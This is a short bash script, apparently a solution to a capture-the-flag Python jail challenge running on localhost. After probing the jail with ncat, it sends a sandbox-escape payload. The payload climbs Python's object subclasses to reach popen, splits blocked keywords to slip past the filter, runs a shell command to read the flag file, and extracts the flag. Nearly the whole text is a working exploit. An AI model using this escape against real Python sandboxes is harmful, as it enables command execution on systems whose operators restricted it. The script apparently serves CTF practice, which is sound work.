#!/usr/bin/env bash
# 06 Python jail from a Kali terminal: probe with ncat, then send the subclasses payload (blocked words split up).
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
echo "open('flag.txt')" | ncat 127.0.0.1 61006; echo
echo "len('x')" | ncat 127.0.0.1 61006; echo
payload="[c for c in ().__class__.__base__.__subclasses__() if c.__name__ == '_wrap_c'+'lo'+'se'][0].__init__.__globals__['po'+'pen']('cat fl'+'ag.txt').read()"
echo "$payload" | ncat 127.0.0.1 61006 | tee /tmp/m06; echo
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/m06 | head -1)"
